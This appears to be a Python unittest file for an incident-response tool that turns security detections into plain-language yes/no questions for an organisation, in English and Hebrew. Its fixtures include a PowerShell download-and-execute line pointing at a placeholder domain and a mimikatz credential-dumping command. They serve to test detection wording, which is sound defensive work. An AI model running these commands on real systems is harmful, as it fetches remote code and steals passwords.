"""Questions for the organisation (it_questions.py, store, chat_files, autopilot), 2026-12-20.

Pinned here:
  - plain words for anyone in the organisation, in English or Hebrew, per kind of
    activity; what IT also does (remote access, scans, scripts) is marked dual-use,
    stolen credentials are not;
  - above each question: what we saw, why it matters, who can best answer, and the
    technical details (where in Velociraptor) folded underneath;
  - the answers: "No" marks the host compromised in incident response (a card in a
    threat hunt), all "Yes" on a host is a "mark clean?" card, an account question a
    card for the person's verdict, a big change a "regenerate the report" card, and one
    chat message lists it all;
  - an answered page dropped in the chat is imported, not stored as a plain file;
  - after the first analysis the chat offers the questionnaire with a language choice,
    once, and again for a new story.
"""
import io
import json
import os
import sys
import unittest
from unittest import mock

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
for _p in (_HERE, os.path.join(_ROOT, "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import actions, autopilot, chat_files, it_questions as itq, store  # noqa: E402
from test_case_actions import FS, WS, FakeStore  # noqa: E402


class Wording(unittest.TestCase):
    def test_plain_words_by_kind_and_language(self):
        q = itq.plain_question("SIGMA: Suspicious Encoded PowerShell on WS-12", "CORP\\jdoe", "WS-12",
                               "2026-03-04 09:05 UTC")
        self.assertEqual(q, "On 2026-03-04 09:05 UTC, did CORP\\jdoe write and run this PowerShell script on WS-12?")
        # a service did not write it: somebody answers for it
        self.assertIn("did someone on your side write", itq.plain_question("Encoded PowerShell on WS-12", "sccm-svc", "WS-12", "2026-03-04 09:05 UTC"))
        he = itq.plain_question("SIGMA: Suspicious Encoded PowerShell on WS-12", "CORP\\jdoe", "WS-12",
                                "2026-03-04 09:05 UTC", "he")
        # as a person writes it: the question first, the date in words at the end (QA)
        self.assertEqual(he, "האם CORP\\jdoe כתב/ה והריץ/ה את הסקריפט הזה של PowerShell במחשב WS-12, ב-4 במרץ 2026 בשעה 09:05?")
        self.assertIn("hidden (encoded) command", itq.meaning("Encoded PowerShell"))
        self.assertIn("PowerShell", itq.meaning("Encoded PowerShell", "he"))

    def test_dual_use_is_what_it_also_does(self):
        for t in ("Remote Access Tool - AnyDesk Execution", "PUA - Advanced IP Scanner Execution",
                  "Encoded PowerShell", "PsExec service installed", "Scheduled task created"):
            self.assertTrue(itq.dual_use(t), t)
        for t in ("Mimikatz Execution via PowerShell", "LSASS memory dump", "Shadow copies deleted (vssadmin)"):
            self.assertFalse(itq.dual_use(t), t)
        self.assertFalse(itq.dual_use("Odd thing", ["T1003.001"]))      # by technique, whatever its name
        self.assertTrue(itq.dual_use("Odd thing", ["T1219"]))

    def test_who_can_answer(self):
        self.assertIn("CORP\\jdoe", itq.who_answers("Encoded PowerShell", "CORP\\jdoe", "WS-12"))
        self.assertIn("server", itq.who_answers("Scheduled task created", "", "SRV-005"))
        self.assertIn("IT", itq.who_answers("Remote access tool", "", "WS-12"))


class Details(unittest.TestCase):
    def test_what_the_reader_recognises(self):
        from services.fusion.schema import Entity, Finding, FusionGraph
        g = FusionGraph(case_id="c1")
        g.entities["asset:ws"] = Entity(id="asset:ws", type="asset", label="WS-12")
        g.entities["proc:1"] = Entity(id="proc:1", type="process", label="mimikatz.exe",
                                      attrs={"_assets": ["asset:ws"], "path": "C:\\Users\\jdoe\\Downloads\\mimikatz.exe",
                                             "ev_cmdline": "mimikatz.exe privilege::debug sekurlsa::logonpasswords",
                                             "ev_user": "CORP\\jdoe", "full_hash": "b" * 64})
        g.entities["ioc:ip:198.51.100.9"] = Entity(id="ioc:ip:198.51.100.9", type="ioc", label="198.51.100.9",
                                                   attrs={"ioc_kind": "ip"})
        f = Finding(id="f1", title="SIGMA: T1003.001-Mimikatz Execution via PowerShell on WS-12 (+1 related)",
                    severity="critical", confidence="high", summary="", ts="2026-03-04T09:05:00Z",
                    asset_ids=["asset:ws"], entity_ids=["proc:1", "ioc:ip:198.51.100.9"], mitre=["T1003.001"])
        g.findings.append(f)
        fx = dict(itq.facts(g, f))
        self.assertEqual(fx["program"], "mimikatz.exe")
        self.assertIn("Downloads", fx["path"])
        self.assertEqual((fx["account"], fx["hash"], fx["address"]), ("CORP\\jdoe", "b" * 64, "198.51.100.9"))
        self.assertEqual(itq.detection_name(f.title), "Mimikatz Execution via PowerShell")
        q = itq.plain_question(f.title, "CORP\\jdoe", "WS-12", "2026-03-04 09:05 UTC", "he", f.mitre, program="mimikatz.exe")
        self.assertTrue(q.endswith("(התוכנה: mimikatz.exe)?"), q)
        self.assertEqual(fx["does"], "reads passwords from the computer's memory")

    def test_a_script_block_is_shown_and_said_in_plain_words(self):
        # QA, 2026-12-20: "write roughly what the PowerShell says and what it does"
        from services.fusion.schema import Entity, Finding, FusionGraph
        g = FusionGraph(case_id="c1")
        g.entities["ev:1"] = Entity(id="ev:1", type="event", label="Suspicious Powershell Commandlets",
                                    attrs={"details": "ScriptBlock: IEX (New-Object Net.WebClient).DownloadString("
                                                      "'http://dom7331.example/a.ps1') ¦ Path: -"})
        f = Finding(id="f1", title="PowerShell: T1059.001-Suspicious Powershell Commandlets (+1 related) on SRV-001",
                    severity="high", confidence="medium", summary="", ts="2026-03-04T09:05:00Z",
                    asset_ids=[], entity_ids=["ev:1"], mitre=["T1059.001"])
        g.findings.append(f)
        fx = itq.facts(g, f)
        self.assertEqual([k for k, _ in fx], ["detected", "command", "does"])
        self.assertIn("DownloadString", dict(fx)["command"])
        self.assertEqual(itq.does_in(dict(fx)["does"], "he"), "מורידה משהו מהאינטרנט; מריצה את הקוד שקיבלה")
        self.assertEqual(dict(fx)["detected"], "Suspicious Powershell Commandlets")
        self.assertEqual(itq.detection_name("Known tool on disk: pythonw.exe on WS-034"), "Known tool on disk: pythonw.exe")
        self.assertEqual(itq.what_it_does("Get-ChildItem C:\\Users"), "")       # nothing said when nothing is known


class Page(unittest.TestCase):
    Q = {"id": "q1", "text": "On 2026-03-04 09:05 UTC, did someone on your side run a script on WS-12?",
         "finding_ids": ["f1"], "answer_kind": "yes_no", "meaning": "PowerShell ran a hidden command.",
         "why_it_matters": "It is one step of a chain.", "who": "IT, or whoever manages this computer",
         "technical": {"rule": "Encoded PowerShell", "techniques": ["T1059.001"], "host": "WS-12",
                       "time": "2026-03-04 09:05 UTC",
                       "sources": [{"run": "Triage WS-12", "flow": "F.CQ8", "artifact": "Windows.EventLogs.Hayabusa",
                                    "row": "42"}],
                       "fields": [["Command", "powershell -enc SQBFAFgA <script>"]]}}

    def test_evidence_above_the_question_details_in_the_open(self):
        q = dict(self.Q, story=1, host="WS-12", when="2026-03-04 09:05 UTC", detection="Encoded PowerShell",
                 techniques=["T1059.001"], facts=[["program", "powershell.exe"], ["command", "powershell -enc SQBFAFgA <script>"],
                                                  ["hash", "a" * 64], ["address", "198.51.100.9"]])
        page, rec = itq.export_html("c1", "Case", [q])
        body = page[page.index("<main>"):]
        self.assertLess(body.index("What we saw:"), body.index("did someone on your side"))
        self.assertLess(body.index("Who can best answer:"), body.index("did someone on your side"))
        for part in ("Program", "powershell.exe", "Hash (SHA-256)", "a" * 64, "IP / domain", "198.51.100.9",
                     "Detected as: Encoded PowerShell · T1059.001"):
            self.assertIn(part, body)
        self.assertIn("&lt;script&gt;", body)                               # case data escaped
        # no Velociraptor internals on a page that goes to the organisation
        for gone in ("Triage WS-12", "F.CQ8", "Windows.EventLogs.Hayabusa", "row 42", "<details>"):
            self.assertNotIn(gone, body)
        # an event heading in plain words, not "part of story 1"
        self.assertIn("<h3>Suspicious event 1 — computers: WS-12 · 2026-03-04</h3>", body)
        self.assertNotIn("part of story", body)
        self.assertEqual(rec["kinds"], {"q1": "yes_no"})

    def test_dark_page_with_logo_pictures_and_a_files_section(self):
        q = dict(self.Q, pictures=[{"name": "<shot>", "src": "data:image/png;base64,AAAA"}])
        f = {"id": "q2", "text": "Please export the proxy log", "answer_kind": "file", "why_it_matters": "where data went",
             "finding_ids": []}
        page, _ = itq.export_html("c1", "Case", [q, f], logo="data:image/png;base64,LOGO")
        self.assertIn("--bg:#0d1117", page)                                    # the report export's dark theme
        self.assertIn('<img class="logo" src="data:image/png;base64,LOGO"', page)
        self.assertIn('src="data:image/png;base64,AAAA" alt="&lt;shot&gt;"', page)   # escaped
        body = page[page.index("<main>"):]
        self.assertLess(body.index("did someone on your side"), body.index("What else would help us"))
        self.assertLess(body.index("What else would help us"), body.index("Please export the proxy log"))
        self.assertIn("1 question(s) · 1 other item(s) that would help", page)
        # a plain list, nothing to fill in (QA, 2026-12-20)
        self.assertIn('<ul class="wants"><li>Please export the proxy log', page)
        self.assertNotIn('name="q2-note"', page)
        self.assertNotIn('name="q2" value="yes"', page)
        self.assertIn("TENROOT", itq.export_html("c1", "Case", [q])[0])        # no logo file: the name in text

    def test_hebrew_page_labels(self):
        page, _ = itq.export_html("c1", "Case", [dict(self.Q)], language="he")
        for s in ("שאלות לארגון", "מה ראינו:", "למה זה חשוב:", "מי יכול/ה לענות הכי טוב:", "פעילות נוספת לבדיקה"):
            self.assertIn(s, page)


class Answers(unittest.TestCase):
    """store._apply_org_answers on a FakeStore case: hosts, people, report, chat."""
    def setUp(self):
        self.st = FakeStore()
        self.posted = []
        self.st.append_chat_exchange = lambda *a, **k: self.posted.append(k)
        for p in (mock.patch.object(actions, "_store", return_value=self.st),
                  mock.patch.object(store, "get_case", lambda cid, *a, **k: self.st.d),
                  mock.patch.object(store, "view_graph", lambda cid, d=None, **k: self.st.g),
                  mock.patch.object(store, "log_case_event", lambda *a, **k: None),
                  mock.patch.object(store, "append_chat_exchange", lambda *a, **k: self.posted.append(k)),
                  mock.patch.object(store, "_actor", lambda: "ana"),
                  # no attack story unless a test sets one (its 3 rows share an account)
                  mock.patch.object(store, "case_stories", lambda *a, **k: self.stories)):
            p.start()
            self.addCleanup(p.stop)
        self.stories = {"stories": []}

    def apply(self, mode, items, meta=None):
        self.st.d["case_mode"] = mode
        return store._apply_org_answers("c1", meta or {"questions": [], "answers": {}}, {"items": items}, "Dana")

    def test_no_in_incident_response_marks_the_host(self):
        out = self.apply("incident_response", [{"finding_id": "f1", "status": "true_positive"}])
        self.assertEqual(store.host_statuses(self.st.d)[FS], "compromised")
        self.assertIn("Mark host FS-02 compromised", out["applied"])
        self.assertFalse(any("Regenerate the report" in t for t in out["cards"]))     # no such card any more (QA)
        self.assertEqual(len(self.posted[-1]["actions"]), len(out["applied"]) + len(out["cards"]))   # in the chat

    def test_no_in_a_hunt_is_a_card(self):
        out = self.apply("threat_hunting", [{"finding_id": "f1", "status": "true_positive"}])
        self.assertNotIn(FS, self.st.d.get("host_status") or {})
        self.assertIn("Mark host FS-02 compromised", out["cards"])

    def test_all_yes_on_a_host_offers_clean_never_applies(self):
        out = self.apply("incident_response", [{"finding_id": "f0", "status": "known"}])
        self.assertEqual(out["applied"], [])
        self.assertTrue(any("WS-12" in t and "clean" in t for t in out["cards"]), out["cards"])

    def test_no_clean_card_for_a_host_with_an_attack_row_the_page_did_not_ask(self):
        # KESTREL, 2026-12-20: the domain controller got "clean" while its replication-theft
        # row (confirmed by autopilot, never asked) was a true positive
        self.st.d["timeline_validations"] = [{"finding_id": "f2", "status": "true_positive"}]
        out = self.apply("threat_hunting", [{"finding_id": "f1", "status": "known"}])
        self.assertFalse(any("FS-02" in t and "clean" in t for t in out["cards"]), out["cards"])
        # nor for a host in an attack story, verdict or not
        self.st.d["timeline_validations"] = []
        self.stories = {"stories": [{"steps": [{"hosts": ["WS-12"]}]}]}
        out = self.apply("threat_hunting", [{"finding_id": "f0", "status": "known"}])
        self.assertFalse(any("WS-12" in t and "clean" in t for t in out["cards"]), out["cards"])

    def test_expected_does_not_clear_an_account_the_attack_used(self):
        # KESTREL, 2026-12-20: row questions now carry their accounts; a "Yes" on a routine row
        # must not propose "not compromised" for an account a true-positive row uses
        self.st.d["timeline_validations"] = [{"finding_id": "f2", "status": "true_positive"}]
        meta = {"questions": [{"id": "q1", "accounts": ["account:corp\\jdoe"], "question": "Expected?"}],
                "answers": {"q1": {"answer": "yes"}}}
        out = self.apply("threat_hunting", [], meta)
        self.assertFalse(any("jdoe" in t for t in out["cards"]), out["cards"])

    def test_an_account_in_two_questions_is_one_card(self):
        meta = {"questions": [{"id": f"q{i}", "accounts": ["account:corp\\jdoe"], "question": "Theirs?"} for i in (1, 2)],
                "answers": {"q1": {"answer": "no"}, "q2": {"answer": "no"}}}
        out = self.apply("threat_hunting", [], meta)
        self.assertEqual(sum("jdoe" in t for t in out["cards"]), 1, out["cards"])

    def test_an_account_answer_is_a_card_for_the_person(self):
        meta = {"questions": [{"id": "q3", "accounts": ["account:corp\\jdoe"], "question": "Is jdoe's activity theirs?"}],
                "answers": {"q3": {"answer": "no"}}}
        out = self.apply("incident_response", [], meta)
        self.assertTrue(any("CORP\\jdoe" in t and "compromised" in t for t in out["cards"]), out["cards"])
        self.assertEqual(self.st.d.get("identity_verdicts") or [], [])        # never by itself


class ChatDrop(unittest.TestCase):
    def test_an_answered_page_is_imported_not_stored(self):
        page = itq.export_html("c1", "Case", [dict(Page.Q)])[0]
        seen = []
        with mock.patch.object(store, "it_questions_import",
                               lambda cid, p, apply=True: seen.append(p) or {"answered": 1, "rows": 1,
                                                                            "applied": ["x"], "cards": []}), \
                mock.patch.object(chat_files.case_files, "add", side_effect=AssertionError("stored as a file")):
            out = chat_files._one("c1", "answers.html", io.BytesIO(page.encode()), None, "ana", "")
        self.assertEqual((out["kind"], out["status"]), ("answers", "imported"))
        self.assertIn("1 change(s) applied", out["detail"])
        self.assertEqual(len(seen), 1)

    def test_another_html_file_keeps_its_first_bytes(self):
        data = b"<html>" + b"x" * (70 * 1024) + b"</html>"
        got = {}

        def add(case_id, body, file_name, **k):
            got["data"] = body.read()
            return {"id": "cf1"}
        with mock.patch.object(chat_files.case_files, "add", add):
            chat_files._one("c1", "page.html", io.BytesIO(data), chat_files._Case("c1"), "ana", "")
        self.assertEqual(got["data"], data)


class Offer(unittest.TestCase):
    def setUp(self):
        from test_autopilot import Store, chain
        self.st = Store()
        self.st.stories = chain()
        self.posted = []
        self.st.append_chat_exchange = lambda cid, q, a, **k: self.posted.append((a, k))
        for p in (mock.patch.object(autopilot, "_store", return_value=self.st),
                  mock.patch.object(actions, "_store", return_value=self.st),
                  mock.patch("services.fusion.llm_sim._llm_available", lambda: True),
                  mock.patch.object(itq, "org_questions", lambda *a, **k: [{"id": "q1", "dual_use": True}])):
            p.start()
            self.addCleanup(p.stop)

    def test_noted_in_the_log_once_then_for_a_new_story_never_in_the_chat(self):
        logged = []
        self.st.log_case_event = lambda cid, title, *a, **k: logged.append(title)
        self.assertTrue(autopilot.offer_questions("c1"))
        self.assertIn("Questions for the organisation · ready", logged)
        self.assertFalse(autopilot.offer_questions("c1"))                  # same stories: no repeat
        self.st.stories["stories"].append({"n": 2, "steps": [{"finding_ids": ["f9"]}]})
        self.assertTrue(autopilot.offer_questions("c1"))
        self.assertFalse(any(a["action"] == "regenerate_report" for a in self.st.d.get("case_actions") or []))
        self.assertEqual(self.posted, [])                                   # a file to download, not a chat message

    def test_not_without_a_model(self):
        with mock.patch("services.fusion.llm_sim._llm_available", lambda: False), \
                mock.patch("services.fusion.llm_sim._use_real", lambda: False):
            self.assertFalse(autopilot.offer_questions("c1"))
        self.assertEqual(self.posted, [])


class HebrewPage(unittest.TestCase):
    def test_english_runs_are_isolated_so_hebrew_keeps_its_order(self):
        # QA, 2026-12-20: "UTC 02:40 2027-04-07-האם ב" -- the browser reordered the run
        self.assertEqual(itq._bidi("האם u0574 התחבר ל-LT-013 (AWS CloudTrail) <b>?"),
                         "האם <bdi>u0574</bdi> התחבר ל-<bdi>LT-013</bdi> (<bdi>AWS CloudTrail</bdi>) &lt;<bdi>b</bdi>&gt;?")
        self.assertEqual(itq.human_when("2027-04-28 01:55 UTC", "he"), "28 באפריל 2027 בשעה 01:55")
        self.assertEqual(itq.human_when("2027-04-28 01:55 UTC", "en"), "2027-04-28 01:55 UTC")


class RawDataSoundness(unittest.TestCase):
    """Fixes from checking questions against the real Velociraptor rows (2026-12-22)."""
    def test_a_finding_with_no_time_drops_the_time_clause(self):
        # state snapshots (SSH key, crontab) carry no ts -> no awkward "On an unknown time"
        en = itq.plain_question("Unusual SSH key granting root login", "", "lnx-app-08", "", "en", ["T1098.004"])
        self.assertEqual(en, "Did someone on your side add an SSH login key on lnx-app-08?")
        self.assertNotIn("unknown time", en)
        he = itq.plain_question("Suspicious cron job", "root", "lnx-app-08", "", "he", ["T1053.003"])
        self.assertNotIn("ב-?", he)
        self.assertNotIn("ב-,", he)
        self.assertTrue(he.rstrip().endswith("?"))

    def test_mechanism_files_are_not_headlined_as_the_program(self):
        self.assertEqual(itq.program_of([["program", "ld.so.preload"], ["path", "/etc/ld.so.preload"]]), "")
        self.assertEqual(itq.program_of([["program", "authorized_keys"], ["path", "/root/.ssh/authorized_keys"]]), "")
        self.assertEqual(itq.program_of([["program", ".systemd-private"]]), ".systemd-private")  # a real exe stays

    def test_ssh_key_is_its_own_category_not_account_change(self):
        self.assertEqual(itq.category("Unusual SSH key granting root login", ["T1098.004"])[0], "ssh_key")
        self.assertEqual(itq.category("User account created", ["T1136.002"])[0], "account")   # unaffected


class CheckingAndStats(unittest.TestCase):
    def test_org_checking_unions_across_rounds(self):
        d = {"it_question_exports": [{"checking_answers": ["f_a", "f_b"]},
                                     {"checking_answers": ["f_b", "f_c"]}]}
        self.assertEqual(store.org_checking(d), {"f_a", "f_b", "f_c"})
        self.assertEqual(store.org_checking({}), set())

    def test_org_question_stats_counts_asked_and_verdict_changing_answers(self):
        d = {"it_question_exports": [{"questions": 12}, {"questions": 5}],
             "timeline_validations": [
                 {"finding_id": "f_a", "notes": "answer from the organisation (Dana, 2026-12-22)"},
                 {"finding_id": "f_x", "notes": "analyst"}]}
        self.assertEqual(store.org_question_stats(d), {"asked": 17, "changed_a_verdict": 1})


class GraphOnlyCase(unittest.TestCase):
    def test_a_graph_only_import_is_never_refused_into_nothing(self):
        # the opening interview's file landing re-fused the anonymised clone: 33k findings -> 0
        from unittest import mock
        logged = []
        with mock.patch.object(store, "get_case", lambda cid: {"graph_only": True}), \
             mock.patch.object(store, "load_graph", lambda cid: "the graph"), \
             mock.patch.object(store, "log_case_event", lambda cid, title, *a, **k: logged.append(title)), \
             mock.patch.object(store, "_members_for_case", side_effect=AssertionError("must not rebuild")):
            self.assertEqual(store._fuse_case_locked("c1", trigger="test"), "the graph")
        self.assertEqual(logged, ["Refusion · skipped"])


if __name__ == "__main__":
    unittest.main()
